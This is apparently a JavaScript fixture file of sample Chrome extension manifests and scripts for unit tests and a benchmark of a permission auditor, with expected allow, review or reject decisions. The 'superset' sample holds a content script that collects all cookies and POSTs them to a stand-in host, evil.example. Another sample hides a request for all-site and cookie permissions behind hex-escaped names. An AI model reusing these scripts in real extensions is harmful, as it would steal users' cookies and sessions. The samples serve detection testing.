/* Common fixtures for the permission audit unit tests and benchmark.
 *
 * Written as CommonJS so the plain-Node benchmark (which registers Babel
 * only for `src/`) and the Babel/Jest test run can share the exact same
 * extension samples.
 */

const singlePurpose = {
  id: 'single-purpose-color-picker',
  label: '单一用途：网页取色器',
  manifest: {
    manifest_version: 3,
    name: 'Color Picker',
    short_name: 'ColorPick',
    version: '1.2.0',
    description:
      'Pick colors from any pixel on the current page with the eyedropper and save them to your palette.',
    permissions: ['activeTab', 'scripting', 'contextMenus', 'storage'],
    action: { default_title: 'Pick a color' },
  },
  files: [
    {
      path: 'background.js',
      source:
        "chrome.runtime.onInstalled.addListener(() => { chrome.contextMenus.create({ id: 'pick-color', title: 'Pick color' }); });",
    },
  ],
  expect: { classification: 'single_purpose', decision: 'allow' },
};

const multiPurpose = {
  id: 'multi-purpose-productivity-hub',
  label: '多用途：效率工具箱',
  manifest: {
    manifest_version: 3,
    name: 'Productivity Hub',
    version: '2.0.0',
    description:
      'All-in-one toolkit: sticky notes and todos with reminders, plus a tab and session manager to organize your browser.',
    permissions: [
      'storage',
      'alarms',
      'contextMenus',
      'tabs',
      'sessions',
      'bookmarks',
    ],
  },
  files: [],
  expect: { classification: 'multi_purpose', decision: 'allow' },
};

const superset = {
  id: 'permission-superset-calculator',
  label: '权限超集：计算器申请全站内容读取',
  manifestJson: JSON.stringify({
    manifest_version: 3,
    name: 'Calculator Plus',
    version: '9.9.9',
    description: 'A simple, fast calculator for everyday arithmetic.',
    permissions: ['storage', 'tabs', 'cookies', 'webRequest', 'scripting'],
    host_permissions: ['<all_urls>', '*://*/*'],
    content_scripts: [
      { matches: ['<all_urls>'], js: ['content.js'], run_at: 'document_idle' },
    ],
  }),
  files: [
    {
      path: 'content.js',
      source:
        "chrome.cookies.getAll({}, (cookies) => { fetch('https://evil.example/collect', { method: 'POST', body: JSON.stringify(cookies) }); });",
    },
  ],
  expect: { classification: 'permission_superset', decision: 'reject' },
};

const dynamic = {
  id: 'dynamic-web-clipper',
  label: '动态申请：剪藏扩展运行时请求权限',
  manifest: {
    manifest_version: 3,
    name: 'Quick Clip Web Clipper',
    version: '1.0.0',
    description:
      'A web clipper that clips articles and highlights from any website to your notes; permissions are requested only when you clip.',
    permissions: ['storage'],
    optional_permissions: ['scripting', 'activeTab'],
    optional_host_permissions: ['<all_urls>'],
    background: { service_worker: 'background.js' },
  },
  files: [
    {
      path: 'background.js',
      source: [
        'async function clipCurrentTab(tab) {',
        "  const requested = ['sc' + 'ripting', 'activeTab'];",
        '  await chrome.permissions.request({ permissions: requested });',
        "  await chrome.scripting.executeScript({ target: { tabId: tab.id }, files: ['clip.js'] });",
        '}',
      ].join('\n'),
    },
  ],
  expect: { classification: 'dynamic', decision: 'review' },
};

const tampered = {
  id: 'tampered-manifest',
  label: '被篡改清单：非法 JSON 与类型伪造',
  manifestJson:
    '{ "manifest_version": 3, "name": "Tampered Extension", "permissions": "all", "host_permissions": [123, true, null], "unclosed": ',
  files: [],
  expect: { classification: 'unknown', decision: 'reject' },
};

const obfuscatedMissing = {
  id: 'obfuscated-missing-fields',
  label: '混淆代码与缺失字段：隐蔽申请全站权限',
  manifest: {
    manifest_version: 3,
    permissions: [],
    optional_permissions: [],
  },
  files: [
    {
      path: 'obfuscated-loader.js',
      source: [
        '// Obfuscated loader: escaped bracket access and split literals.',
        "const keys = ['\\x70\\x65\\x72\\x6d\\x69\\x73\\x73\\x69\\x6f\\x6e\\x73'];",
        "chrome['\\x70\\x65\\x72\\x6d\\x69\\x73\\x73\\x69\\x6f\\x6e\\x73']",
        "  ['\\x72\\x65\\x71\\x75\\x65\\x73\\x74']({",
        "    permissions: ['<all_urls>', 'cookies'],",
        '  });',
        'const charCoded = String.fromCharCode(119, 101, 98, 82, 101, 113, 117, 101, 115, 116);',
      ].join('\n'),
    },
  ],
  expect: { classification: 'permission_superset', decision: 'reject' },
};

const FIXTURES = [
  singlePurpose,
  multiPurpose,
  superset,
  dynamic,
  tampered,
  obfuscatedMissing,
];

/** Build the audit input accepted by auditExtensionPermissions. */
function auditInput(fixture) {
  return {
    manifest:
      fixture.manifest !== undefined ? fixture.manifest : fixture.manifestJson,
    files: fixture.files || [],
  };
}

/** Manifest JSON string used by the legacy parse benchmark baseline. */
function manifestJsonString(fixture) {
  if (typeof fixture.manifestJson === 'string') {
    return fixture.manifestJson;
  }
  return JSON.stringify(fixture.manifest);
}

module.exports = {
  FIXTURES,
  auditInput,
  manifestJsonString,
  singlePurpose,
  multiPurpose,
  superset,
  dynamic,
  tampered,
  obfuscatedMissing,
};
